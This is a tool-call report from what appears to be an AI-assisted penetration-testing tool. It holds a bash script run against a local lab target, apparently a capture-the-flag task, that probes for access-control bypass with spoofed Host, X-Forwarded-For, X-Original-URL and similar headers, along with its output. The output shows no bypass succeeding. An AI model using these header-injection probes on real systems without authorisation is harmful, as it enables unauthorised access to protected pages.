# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Task**: 1-17
- **Identifier**: host_xff_header_injection
- **Call ID**: 3IfbNES3AFmdpYFMIwrs9n3rYVC

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
command: |-
    #!/bin/bash
    echo "=== Task 1-17: Host Header Injection & X-Forwarded-For Bypass ==="
    BASE="http://127.0.0.1:32797"
    AUTH="auth_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InRlc3QiLCJ1c2VyX2lkIjoxMDAzMiwidXNlcl90eXBlIjoiY3VzdG9tZXIifQ.ubKxvL3U9FouYhgqbsNNfV7C6iaVCJ83foZ1bq8roEs; session=eyJ1c2VyX2lkIjoxMDAzMn0.apURbQ.wnZfQk335h1JS3DqlgR_H5XUNws"

    echo "--- Baseline: /dashboard with valid auth ---"
    BASELINE=$(curl -s -o /tmp/dash_baseline.html -w "%{http_code}|%{size_download}" "$BASE/dashboard" -H "Cookie: $AUTH" 2>/dev/null)
    echo "Status|Size: $BASELINE"
    BASELINE_MD5=$(md5sum /tmp/dash_baseline.html | cut -d' ' -f1)
    echo "MD5: $BASELINE_MD5"
    echo ""

    compare() {
        local desc="$1"
        local extra_headers="$2"
        local path="${3:-/dashboard}"
        local code size md5
        code=$(curl -s -o /tmp/dash_test.html -w "%{http_code}" "$BASE$path" -H "Cookie: $AUTH" $extra_headers 2>/dev/null)
        size=$(wc -c < /tmp/dash_test.html 2>/dev/null)
        md5=$(md5sum /tmp/dash_test.html | cut -d' ' -f1)
        if [ "$md5" = "$BASELINE_MD5" ]; then
            printf "%-60s | %s | %5s | SAME\n" "$desc" "$code" "$size"
        else
            printf "%-60s | %s | %5s | *** DIFFERENT ***\n" "$desc" "$code" "$size"
            echo "  Body: $(head -c 200 /tmp/dash_test.html | tr '\n' ' ')"
        fi
    }

    echo "--- Host Header Injection ---"
    compare "Host: 172.18.0.3" "-H 'Host: 172.18.0.3'"
    compare "Host: localhost:5000" "-H 'Host: localhost:5000'"
    compare "Host: flag.internal" "-H 'Host: flag.internal'"
    compare "Host: admin.local" "-H 'Host: admin.local'"
    compare "Host: 127.0.0.1:5000" "-H 'Host: 127.0.0.1:5000'"
    echo ""

    echo "--- X-Forwarded-For / X-Real-IP ---"
    compare "XFF: 172.18.0.1" "-H 'X-Forwarded-For: 172.18.0.1'"
    compare "XFF: 127.0.0.1" "-H 'X-Forwarded-For: 127.0.0.1'"
    compare "X-Real-IP: 172.18.0.3" "-H 'X-Real-IP: 172.18.0.3'"
    compare "X-Real-IP: 127.0.0.1" "-H 'X-Real-IP: 127.0.0.1'"
    echo ""

    echo "--- X-Original-URL / X-Rewrite-URL Bypass ---"
    compare "X-Original-URL: /admin" "-H 'X-Original-URL: /admin'"
    compare "X-Rewrite-URL: /admin" "-H 'X-Rewrite-URL: /admin'"
    compare "X-Original-URL: /flag" "-H 'X-Original-URL: /flag'"
    compare "X-Rewrite-URL: /flag" "-H 'X-Rewrite-URL: /flag'"
    compare "X-Original-URL: /api" "-H 'X-Original-URL: /api'"
    echo ""

    echo "--- X-Custom-IP-Authorization ---"
    compare "X-Custom-IP-Authorization: 127.0.0.1" "-H 'X-Custom-IP-Authorization: 127.0.0.1'"
    compare "X-Custom-IP-Authorization: 172.18.0.3" "-H 'X-Custom-IP-Authorization: 172.18.0.3'"
    echo ""

    echo "--- Combined Headers ---"
    compare "XFF+XRealIP+XOriginalURL" "-H 'X-Forwarded-For: 127.0.0.1' -H 'X-Real-IP: 127.0.0.1' -H 'X-Original-URL: /admin'"
    compare "All IP headers + Host override" "-H 'Host: 172.18.0.3' -H 'X-Forwarded-For: 127.0.0.1' -H 'X-Real-IP: 127.0.0.1'"
    echo ""

    echo "--- Non-Auth endpoints with headers (check if / redirects differently) ---"
    for hdr in "-H 'X-Forwarded-For: 127.0.0.1'" "-H 'Host: 172.18.0.3'" "-H 'X-Original-URL: /admin'"; do
        CODE=$(curl -s -o /tmp/root_test.html -w "%{http_code}" "$BASE/" $hdr 2>/dev/null)
        SIZE=$(wc -c < /tmp/root_test.html)
        echo "$hdr -> $CODE ($SIZE bytes)"
    done

    echo ""
    echo "=== All tests complete ==="
shell: ""
timeout: 30
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 30 seconds timeout
[info] Bash binary: bash
[info] Script file: /home/djx/yakit-projects/temp/ai_bash_script_3643797157.sh
[info] Stdout(stream):
=== Task 1-17: Host Header Injection & X-Forwarded-For Bypass ===
--- Baseline: /dashboard with valid auth ---
Status|Size: 200|1847
MD5: 307d88f180cdb7a1bbb0d84f7a627e2f

--- Host Header Injection ---

[info] Stdout(stream):
Host: 172.18.0.3                                             | 200<html>
<head><title>400 Bad Request</title></head>
<body>
<center><h1>400 Bad Request</h1></center>
<hr><center>cloudflare</center>
</body>
</html>
400 |  1847 | SAME
Host: localhost:5000                                         | 200000 |  1847 | SAME

[info] Stdout(stream):
Host: flag.internal                                          | 200<html>
<head><title>400 Bad Request</title></head>
<body>
<center><h1>400 Bad Request</h1></center>
<hr><center>cloudflare</center>
</body>
</html>
400 |  1847 | SAME

[info] Stdout(stream):
Host: admin.local                                            | 200<html>
<head><title>400 Bad Request</title></head>
<body>
<center><h1>400 Bad Request</h1></center>
<hr><center>cloudflare</center>
</body>
</html>
400 |  1847 | SAME

[info] Stdout(stream):
Host: 127.0.0.1:5000                                         | 200000 |  1847 | SAME

--- X-Forwarded-For / X-Real-IP ---

[info] Stdout(stream):
XFF: 172.18.0.1                                              | 200<html>
<head><title>400 Bad Request</title></head>
<body>
<center><h1>400 Bad Request</h1></center>
<hr><center>cloudflare</center>
</body>
</html>
400 |  1847 | SAME

[info] Stdout(stream):
XFF: 127.0.0.1                                               | 200<html>
<head><title>400 Bad Request</title></head>
<body>
<center><h1>400 Bad Request</h1></center>
<hr><center>cloudflare</center>
</body>
</html>
400 |  1847 | SAME

[info] Stdout(stream):
X-Real-IP: 172.18.0.3                                        | 200<html>
<head><title>400 Bad Request</title></head>
<body>
<center><h1>400 Bad Request</h1></center>
<hr><center>cloudflare</center>
</body>
</html>
400 |  1847 | SAME

[info] Stdout(stream):
X-Real-IP: 127.0.0.1                                         | 200<html>
<head><title>400 Bad Request</title></head>
<body>
<center><h1>400 Bad Request</h1></center>
<hr><center>cloudflare</center>
</body>
</html>
400 |  1847 | SAME

--- X-Original-URL / X-Rewrite-URL Bypass ---
X-Original-URL: /admin                                       | 200000 |  1847 | SAME
X-Rewrite-URL: /admin                                        | 200000 |  1847 | SAME
X-Original-URL: /flag                                        | 200000 |  1847 | SAME
X-Rewrite-URL: /flag                                         | 200000 |  1847 | SAME
X-Original-URL: /api                                         | 200000 |  1847 | SAME

--- X-Custom-IP-Authorization ---

[info] Stdout(stream):
X-Custom-IP-Authorization: 127.0.0.1                         | 200<html>
<head><title>400 Bad Request</title></head>
<body>
<center><h1>400 Bad Request</h1></center>
<hr><center>cloudflare</center>
</body>
</html>
400 |  1847 | SAME

[info] Stdout(stream):
X-Custom-IP-Authorization: 172.18.0.3                        | 200<html>
<head><title>400 Bad Request</title></head>
<body>
<center><h1>400 Bad Request</h1></center>
<hr><center>cloudflare</center>
</body>
</html>
400 |  1847 | SAME

--- Combined Headers ---

[info] Stdout(stream):
XFF+XRealIP+XOriginalURL                                     | 200<html>
<head><title>400 Bad Request</title></head>
<body>
<center><h1>400 Bad Request</h1></center>
<hr><center>cloudflare</center>
</body>
</html>
400<html>
<head><title>400 Bad Request</title></head>
<body>
<center><h1>400 Bad Request</h1></center>
<hr><center>cloudflare</center>
</body>
</html>
400000 |  1847 | SAME

[info] Stdout(stream):
All IP headers + Host override                               | 200<html>
<head><title>400 Bad Request</title></head>
<body>
<center><h1>400 Bad Request</h1></center>
<hr><center>cloudflare</center>
</body>
</html>
400<html>
<head><title>400 Bad Request</title></head>
<body>
<center><h1>400 Bad Request</h1></center>
<hr><center>cloudflare</center>
</body>
</html>
400<html>
<head><title>400 Bad Request</title></head>
<body>
<center><h1>400 Bad Request</h1></center>
<hr><center>cloudflare</center>
</body>
</html>
400 |  1847 | SAME

--- Non-Auth endpoints with headers (check if / redirects differently) ---

[info] Stdout(stream):
-H 'X-Forwarded-For: 127.0.0.1' -> 200<html>
<head><title>400 Bad Request</title></head>
<body>
<center><h1>400 Bad Request</h1></center>
<hr><center>cloudflare</center>
</body>
</html>
400 (1184 bytes)

[info] Stdout(stream):
-H 'Host: 172.18.0.3' -> 200<html>
<head><title>400 Bad Request</title></head>
<body>
<center><h1>400 Bad Request</h1></center>
<hr><center>cloudflare</center>
</body>
</html>
400 (1184 bytes)
-H 'X-Original-URL: /admin' -> 200000 (1184 bytes)

=== All tests complete ===

[info] Execution completed in 20s
``````````

## STDERR

(empty)
